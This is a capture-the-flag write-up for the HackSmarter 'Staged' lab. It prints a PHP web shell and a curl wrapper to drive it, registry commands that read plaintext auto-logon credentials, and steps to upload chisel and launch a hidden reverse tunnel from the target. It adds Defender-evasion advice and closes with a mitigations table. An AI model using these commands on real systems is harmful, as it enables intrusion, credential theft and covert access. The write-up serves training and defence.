# HackSmarter — Staged

> **The pitch:** someone already broke into the upload form and left you a 30-byte PHP web shell. Behind it sits a Windows box with auto-logon configured in plaintext, Defender watching the door, and a MariaDB server that Kali is not allowed to reach. *Staged* is a heist in four acts: borrow the foothold, read the registry, reverse the direction of the tunnel, and walk out with the token.

| Field | Value |
|---|---|
| **Platform** | HackSmarter |
| **Difficulty** | Medium |
| **Web tier** | `web.hacksmarter` — Windows Server 2022, XAMPP (Apache 2.4.58 / PHP 8.0.30) |
| **DB tier** | `sqlsrv.hacksmarter` — Ubuntu 22.04, MariaDB 10.6.22 |
| **Entry point** | Pre-staged PHP web shell at `/hacksmarter/shell.php` |
| **Credential** | `p.richardson` : `^^CThacker66` (Winlogon auto-logon, **both carets**) |
| **Pivot** | chisel reverse port-forward `R:13306:sqlsrv.hacksmarter:3306` |
| **Flag** | `admin_api_token` in `hacksmarter_db.final_config` |
| **Endpoint defense** | Windows Defender **enabled** — every step below is living-off-the-land |

**Where am I?** Every block is tagged with where it runs:

- `🖥️ Kali` — a terminal on your attack box.
- `🖥️ Kali → web shell` — a command sent through the PHP web shell via the `wcmd` helper defined once below.
- `🌐 Browser` — a manual browser step.
- `Output` blocks are labelled with the machine that produced them.

---

## 1. The lay of the land

The lab brief saves us the awkward part: another operator already found a file upload, exploited it, and left a web shell behind. We inherit the foothold and start asking better questions — *who am I, what can I read, and what can this machine reach that Kali cannot?*

Two hosts do the real work. `web.hacksmarter` is a Windows Server 2022 box running XAMPP; `sqlsrv.hacksmarter` is Ubuntu running MariaDB. There is also a domain controller entry floating around the lab notes, but the solve never touches it — only the web and database entries matter.

First, pin the hostnames using **your session's IPs** (they change whenever the lab resets):

`🖥️ Kali`

```bash
# Add the lab hostnames using the IPs YOUR session hands out (they change on reset)
sudo tee -a /etc/hosts >/dev/null <<'EOF'
10.1.219.131  web.hacksmarter
10.1.73.73    sqlsrv.hacksmarter
10.0.16.241   DC01.hacksmarter.local
EOF
```

`🖥️ Kali`

```bash
# Confirm both hosts resolve before going any further
getent hosts web.hacksmarter sqlsrv.hacksmarter
```

---

## 2. Recon: the world's smallest upload app

A quick scan of the web tier's usual suspects gives us the shape of the box:

`🖥️ Kali`

```bash
# Fingerprint the web tier's common service ports
nmap -sC -sV -p 80,443,3389,5985 web.hacksmarter
```

Output — `🖥️ Kali` (trimmed to the port summary):

```text
80/tcp   open  http          Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
443/tcp  open  ssl/http      Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
```

Windows Server 2022, an Apache/PHP stack, RDP, and WinRM. The site root is the stock XAMPP dashboard, which is about as exciting as it sounds. The actual application lives one folder deeper:

**🌐 Browser** — visit `http://web.hacksmarter/hacksmarter/` and you are greeted by a page titled **File Upload**, a file picker, and one submit button. That is the entire product.

<p align="center">
  <img src="images/01-recon-web.png" width="941" alt="The File Upload app at http://web.hacksmarter/hacksmarter/">
  <br>
  <sub><i>🌐 Browser — the whole application is one unauthenticated upload form.</i></sub>
</p>

Behind that page is a tiny directory: `index.html`, `upload.php`, `shell.php` (30 bytes), and an `uploads/` folder. The handler is almost a textbook example of what *not* to write:

📄 Source — `web.hacksmarter`, `C:\xampp\htdocs\hacksmarter\upload.php` (excerpt)

```php
<?php
$target_dir = "uploads/";
$target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);
$uploadOk = 1;

// *** VULNERABILITY: No checks on file type, extension, or content ***

if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $target_file)) {
```

### What the vulnerability actually is

**Unrestricted file upload leading to remote code execution.** `upload.php` takes whatever arrives in `fileToUpload`, keeps its original filename, and moves it into `uploads/`. There is no extension allowlist, no MIME check, and no content inspection. Because `uploads/` sits inside the web root and Apache is configured to execute `.php`, anything you upload is both stored and executed as the Apache service account.

The previous operator used exactly that to leave a 30-byte shell — `<?php system($_GET['cmd']); ?>` — which the lab leaves in place for us. Convenient. Let's borrow it.

---

## 3. Foothold: borrow the web shell

Driving the shell with `curl` is fine, but typing `--data-urlencode` every time is a chore, and hand-encoding spaces, quotes, and Windows backslashes is a special kind of pain. Define one helper on Kali and it disappears:

`🖥️ Kali`

```bash
# Define wcmd once: sends one Windows command through the shell and prints the response
wcmd() { curl -sG 'http://web.hacksmarter/hacksmarter/shell.php' --data-urlencode "cmd=$1"; }
```

`--data-urlencode` handles the encoding, so `wcmd` takes the whole Windows command as one argument. Wrap commands that contain double quotes in single quotes.

`🖥️ Kali → web shell`

```bash
# Ask the web shell which account Apache runs as
wcmd whoami
```

Output — `🖥️ Kali → web shell`:

```text
ec2amaz-ibnmck4\j.smith
```

<p align="center">
  <img src="images/02-webshell-rce.png" width="503" alt="wcmd whoami returning ec2amaz-ibnmck4\j.smith">
  <br>
  <sub><i>🖥️ Kali → web shell — code execution as <code>j.smith</code>, the Apache service account.</i></sub>
</p>

We are `j.smith`, the account running XAMPP. Not an administrator, but on Windows a service account with command execution is usually enough to read something it should not.

> [!WARNING]
> **Windows Defender is enabled on this box.** Resist muscle memory: credential-dumping frameworks and "potato"-style privilege-escalation binaries are heavily signatured and will be quarantined the moment they hit disk. The good news is we do not need any of them — the next credential is sitting in the registry in plaintext, and the built-in tools can read it without blinking.

Auto-logon is configured on this host, and Windows stores those credentials under the `Winlogon` registry key. `reg query` is a signed Microsoft administrative utility asking a normal registry question — there is nothing for Defender to signature:

`🖥️ Kali → web shell`

```bash
# Read the auto-logon username from the Winlogon key
wcmd 'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName'
```

Output — `🖥️ Kali → web shell`:

```text
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultUserName    REG_SZ    p.richardson
```

`🖥️ Kali → web shell`

```bash
# Read the matching plaintext password from the same key
wcmd 'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword'
```

Output — `🖥️ Kali → web shell`:

```text
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultPassword    REG_SZ    ^^CThacker66
```

<p align="center">
  <img src="images/03-winlogon-creds.png" width="946" alt="Two reg query commands returning p.richardson and ^^CThacker66">
  <br>
  <sub><i>🖥️ Kali → web shell — two built-in registry reads, zero AV alerts, one plaintext password.</i></sub>
</p>

### The Defender workaround, in one sentence

**Use the operating system's own tools.** `reg.exe` and PowerShell are already on the box and already allowed to run; reading the Winlogon key is indistinguishable from routine administration. Later we upload chisel, a Go tunneler with no known-bad signature. The whole chain stays living-off-the-land, so Defender never gets a binary worth flagging.

### Those two carets are not a typo

The stored password is `^^CThacker66` — **both carets are part of it**. `^CThacker66` and `CThacker66` both return `ERROR 1045 (28000): Access denied` from MariaDB. `^` is `cmd.exe`'s escape character, so the value has to survive PHP `system()` → `cmd.exe` → the MySQL client; quote it carefully (single quotes on Kali) and keep both.

### The red herring

While poking around the web root you will trip over `C:\xampp\passwords.txt`:

`🖥️ Kali → web shell`

```bash
# Curiosity check: XAMPP's stock passwords.txt advertises MySQL root with no password
wcmd 'type C:\xampp\passwords.txt'
```

Output — `🖥️ Kali → web shell` (trimmed):

```text
### XAMPP Default Passwords ###

1) MySQL (phpMyAdmin):

   User: root
   Password:
   (means no password!)
```

It sounds promising. It is a trap. That file describes a local XAMPP MySQL install, not the hardened MariaDB on `sqlsrv.hacksmarter` — `root` with an empty password is denied. The Winlogon pair is the one that opens the next door.

---

## 4. The pivot: when the database is a mirage

Try to reach the database directly from Kali:

`🖥️ Kali`

```bash
# Check whether Kali can reach MariaDB on sqlsrv.hacksmarter directly
nmap -p 3306 sqlsrv.hacksmarter
```

Output — `🖥️ Kali`:

```text
PORT     STATE    SERVICE
3306/tcp filtered mysql
```

The host answers pings, but TCP 3306 is `filtered` — the web tier and the database tier sit on different segments, and the database only accepts connections from the web tier. That kills the obvious local port-forward: Kali cannot route to `sqlsrv.hacksmarter:3306`, so there is nothing for Kali to forward *to*. The Windows box is the only machine that can reach the database, which means the connection has to **originate there**.

That is a textbook job for a chisel **reverse** port-forward:

- Kali runs `chisel server -p 8080 --reverse` and acts as the relay.
- The Windows client dials **out** to `Kali:8080` — outbound traffic the web tier allows.
- `R:13306:sqlsrv.hacksmarter:3306` asks the Kali server to listen on `127.0.0.1:13306` and pipe each connection back down the client's already-open session to `sqlsrv.hacksmarter:3306`.

In chisel syntax, `R:` is a *remote* (server-side) listener, as opposed to `L:`, which would listen on the client. That one letter is the entire trick: **the listener lives on Kali, but the dial happens on Windows.**

<p align="center">
  <img src="images/04-reverse-tunnel.png" width="1107" alt="Diagram of the chisel reverse tunnel: Windows dials out to Kali, then connects to MariaDB, while Kali listens on 127.0.0.1:13306">
  <br>
  <sub><i>🖥️ Kali ↔ web tier — Windows originates both connections; Kali only exposes a local listener.</i></sub>
</p>

### Delivery, the easy way

The upload form is staring at us, and the Windows host may not be able to route to Kali for a download anyway. So fetch the Windows build on Kali and push it through `upload.php`.

First, note your callback IP — the address the Windows client should dial. The VPN IP changes between sessions, so always take it from your own `tun0`:

`🖥️ Kali`

```bash
# Print tun0 on one line and note the IP for the Windows client callback
ip -4 -br addr show tun0
```

Output — `🖥️ Kali` (yours will differ):

```text
tun0             UP             10.200.147.174/16
```

Everywhere `10.200.147.174` appears below, substitute **your** `tun0` IP.

`🖥️ Kali`

```bash
# Download the chisel v1.13.1 Windows client zip onto Kali
curl -sL -o chisel.zip https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip
```

`🖥️ Kali`

```bash
# Extract chisel.exe from the zip
unzip -o chisel.zip chisel.exe
```

`🖥️ Kali`

```bash
# Push chisel.exe through the vulnerable upload form
curl -s -F 'fileToUpload=@chisel.exe' http://web.hacksmarter/hacksmarter/upload.php
```

Output — `🖥️ Kali`:

```html
The file chisel.exe has been successfully uploaded.<br>Access it here: /hacksmarter/uploads/chisel.exe
```

It lands at `C:\xampp\htdocs\hacksmarter\uploads\chisel.exe`.

> [!NOTE]
> If you re-upload after a tunnel is already running, Windows will refuse to overwrite the executing `chisel.exe` (`Failed to open stream: Resource temporarily unavailable`). Either skip the upload — it is already in place — or kill the old client first with `wcmd 'taskkill /F /IM chisel.exe'`.

### Start the relay, then call home

Open a dedicated terminal on Kali and start the server (leave it running):

`🖥️ Kali`

```bash
# Start the chisel relay on Kali; leave this terminal open
chisel server -p 8080 --reverse
```

Output — `🖥️ Kali` (timestamps trimmed; your fingerprint will differ):

```text
server: Reverse tunnelling enabled
server: Fingerprint 2Q3NW61K7q80lOXa+dKfvpvJFzhtsf7X5ZsK5fCpEpg=
server: Listening on http://0.0.0.0:8080
```

From the terminal where `wcmd` is defined, launch the Windows client hidden in the background, with stdout and stderr redirected into `uploads/` so we can read them later:

`🖥️ Kali → web shell`

```bash
# Launch the Windows client via the web shell (replace 10.200.147.174 with your tun0 IP)
wcmd "powershell -NoP -Command \"Start-Process 'C:\xampp\htdocs\hacksmarter\uploads\chisel.exe' -ArgumentList 'client','10.200.147.174:8080','R:13306:sqlsrv.hacksmarter:3306' -RedirectStandardOutput 'C:\xampp\htdocs\hacksmarter\uploads\cout.log' -RedirectStandardError 'C:\xampp\htdocs\hacksmarter\uploads\cerr.log' -WindowStyle Hidden\""
```

Two practical notes. First, `Start-Process -WindowStyle Hidden` plus the redirects keeps the client off the console and leaves logs we can read through the shell. Second, the HTTP request may hang or time out while the PHP shell waits on the spawned process — that is expected. Do not trust the HTTP response; verify the tunnel.

`🖥️ Kali`

```bash
# Verify that Kali now has a local listener on 13306
ss -tlnp | grep 13306
```

Output — `🖥️ Kali`:

```text
LISTEN 0      4096                             *:13306            *:*    users:(("chisel",pid=72224,fd=7))
```

`🖥️ Kali → web shell`

```bash
# Read the Windows client log to confirm the outbound dial succeeded
wcmd 'type C:\xampp\htdocs\hacksmarter\uploads\cerr.log'
```

Output — `🖥️ Kali → web shell`:

```text
2026/12/21 21:58:23 client: Connecting to ws://10.200.147.174:8080
2026/12/21 21:58:30 client: Connected (Latency 561.8983ms)
```

<p align="center">
  <img src="images/05-tunnel-proof.png" width="1028" alt="ss showing chisel listening on 13306 and the Windows client log showing Connecting and Connected">
  <br>
  <sub><i>🖥️ Kali — both halves of the proof: a local listener on 13306 and a successful outbound dial from Windows.</i></sub>
</p>

If it is not listening, read `cerr.log` through the shell — a wrong `tun0` IP shows up immediately as a connection error.

> [!TIP]
> **If chisel is blocked in your environment**, the concept matters more than the binary: you need a tunnel where the target originates the connection. Sliver's SOCKS5 proxy (`socks5 start`) combined with `proxychains` is a common alternative — same idea, different plumbing. The rest of the chain does not change.

---

## 5. The database: reading `final_config`

With the tunnel up, `127.0.0.1:13306` on Kali *is* MariaDB on `sqlsrv.hacksmarter`. Time to collect:

`🖥️ Kali`

```bash
# Query final_config through the tunnel (both carets belong to the password)
mysql --skip-ssl -h 127.0.0.1 -P 13306 -u p.richardson -p'^^CThacker66' -t -e 'SELECT * FROM hacksmarter_db.final_config;'
```

Output — `🖥️ Kali` (real token redacted):

```text
+----+-----------------+----------------------------------------+
| id | key_name        | key_value                              |
+----+-----------------+----------------------------------------+
|  1 | admin_api_token | <ADMIN_API_TOKEN_REDACTED>             |
|  2 | system_status   | Operational                            |
+----+-----------------+----------------------------------------+
```

There it is: `admin_api_token = <ADMIN_API_TOKEN_REDACTED>`.

<p align="center">
  <img src="images/06-mariadb-flag.png" width="780" alt="mysql -t output showing admin_api_token with the value redacted">
  <br>
  <sub><i>🖥️ Kali — <code>-t</code> gives the aligned table; the live token is redacted in this writeup.</i></sub>
</p>

### Two flags that matter

**`--skip-ssl` is required.** Modern MySQL clients negotiate TLS by default, and this MariaDB build does not offer it. Without the flag you get:

Output — `🖥️ Kali` (running the same query without `--skip-ssl`):

```text
ERROR 2026 (HY000): TLS/SSL error: SSL is required, but the server does not support it
```

`--skip-ssl` tells the client not to attempt TLS negotiation. (On MySQL 8 clients the equivalent switch is `--ssl-mode=DISABLED`.) Meanwhile `-t` requests the ASCII table layout you see above; without it you get tab-separated columns — less pretty to screenshot.

**The carets survive because of the quotes.** `-p'^^CThacker66'` is single-quoted on Kali so your shell passes both carets untouched to `mysql`; drop a caret and you get `ERROR 1045 (28000): Access denied`.

---

## 6. What would have stopped this?

| Weakness | Mitigation |
|---|---|
| Unrestricted upload: `upload.php` calls `move_uploaded_file()` with no checks | Enforce an extension allowlist, validate MIME and magic bytes, rename files, store uploads outside the web root, and disable `system()` / `exec()` / `shell_exec()` in `php.ini` |
| Plaintext Winlogon `DefaultPassword` | Avoid auto-logon; use gMSA or LAPS-managed accounts; audit the Winlogon key for clear-text credentials; restrict who can read it |
| Web tier can reach both the database and the internet | Least-privilege service account for Apache; segment the DB so only application hosts reach 3306; egress filtering to block outbound tunnels |
| Defender treated as the only endpoint control | Signature-only detection misses living-off-the-land binaries; add behavioral alerting for `Start-Process` from a web service, new listeners, and uploaded executables; enforce AppLocker/WDAC |
| MariaDB without TLS + shared credential | Enable TLS on the database, give the web application its own least-privilege DB user, and rotate credentials after any suspected compromise |
| Unauthenticated chisel relay | If chisel is used legitimately, serve over TLS with `--auth`; alert on long-lived outbound WebSocket sessions |

---

## 7. One-shot solve: `boot2root.py`

The manual path is the lesson; `boot2root.py` is the victory lap. It lives next to this writeup and performs the whole chain on its own, printing a `[1/4]`–`[4/4]` progress trail and a green **FLAG CAPTURED** box at the end:

1. **Recon** — checks `tun0`, the web shell, the web root, and the `passwords.txt` red herring.
2. **Winlogon** — runs `reg query` through the shell (PowerShell is only a fallback) and extracts the credentials.
3. **Reverse tunnel** — uploads `chisel.exe` if needed, starts/reuses `chisel server -p 8080 --reverse`, launches the Windows client with `R:13306:sqlsrv.hacksmarter:3306`, and verifies `127.0.0.1:13306`.
4. **Database** — queries `hacksmarter_db.final_config` over the tunnel and prints the live flag. The flag is never hardcoded; it is read from the database on every run.

> [!IMPORTANT]
> **Update `/etc/hosts` yourself first — the script never edits it and never asks for `sudo`.** Add the lab hostnames by hand using your session's IPs (see [section 1](#1-the-lay-of-the-land)). If `web.hacksmarter` does not resolve, the script stops in preflight and prints the exact lines it needs. `web.hacksmarter` is required on Kali; `sqlsrv.hacksmarter` is resolved by the Windows client, so on Kali it is only a convenience for your own checks.

Requirements: Kali with `curl`, `python3`, and the VPN up. `chisel` for Linux and the Windows client are downloaded automatically (v1.13.1) if missing. If PyMySQL is absent the script tries `pip install --user pymysql` and falls back to the `mysql` CLI.

`🖥️ Kali`

```bash
# Run the complete boot-to-root solve (resumes by skipping stages whose out/ file exists)
python3 boot2root.py
```

`🖥️ Kali`

```bash
# Wipe out/ and replay all four stages from a clean slate
python3 boot2root.py --reset
```

Output — `🖥️ Kali` (abridged, live flag redacted):

```text
[1/4] Reconnaissance
      · whoami        ec2amaz-ibnmck4\j.smith
      · evidence      out/step1_recon.txt

[2/4] Winlogon credentials
      · username      p.richardson
      · password      ^^CThacker66  (both carets are part of it)
      · evidence      out/step2_creds.txt

[3/4] Reverse tunnel (chisel)
      · tunnel        127.0.0.1:13306 -> sqlsrv.hacksmarter:3306  (via 10.200.147.174:8080)
      · evidence      out/step3_tunnel.txt

[4/4] Database - hacksmarter_db.final_config
      · flag          <ADMIN_API_TOKEN_REDACTED>
      · evidence      out/step4_flag.txt

  ╔══════════════════════════════════════════════════════════════╗
  ║                        FLAG CAPTURED                         ║
  ╠══════════════════════════════════════════════════════════════╣
  ║                  <ADMIN_API_TOKEN_REDACTED>                  ║
  ╚══════════════════════════════════════════════════════════════╝
  evidence: out/step4_flag.txt  ·  gg — Staged is solved.
```

Each stage writes an evidence file under `out/` (`step1_recon.txt`, `step2_creds.txt`, `step3_tunnel.txt`, `step4_flag.txt`). `out/` is gitignored, so the live flag stays on your machine; a stage is skipped whenever its output already exists, and `--reset` clears `out/` to replay everything.

### Tested, not just written

| Test | What was done | Result |
|---|---|---|
| **Cold end-to-end** | Killed `chisel.exe` on Windows and `chisel server` on Kali, copied the script to an empty directory with no `out/`, removed the temp cache | Exit 0, live flag extracted in **27 s** |
| **Idempotent re-run** | Immediate second run | Exit 0, all four stages skipped, **2 s** |
| **`--reset`** | Deleted `out/`, re-ran every stage (reusing the live server/tunnel) | Exit 0, all four stages re-ran, **18 s** |
| **Chisel auto-download** | Removed `chisel` from `PATH`, pointed temp dir at an empty folder | Linux `chisel` (11.7 MB) and Windows `chisel.exe` (12.1 MB) v1.13.1 fetched and extracted; upload path exercised separately |
| **Missing hosts entry** | Ran preflight against an unresolvable hostname | Stopped with the exact `/etc/hosts` lines to add; no `sudo`, no edits |

On the cold run the chisel upload itself was skipped because `chisel.exe` was already staged in `uploads/` from the manual walkthrough; the download, extraction, and multipart upload were each exercised separately.

The manual path is still the part worth learning — the script just automates the decisions you have already made. Enjoy the flag.
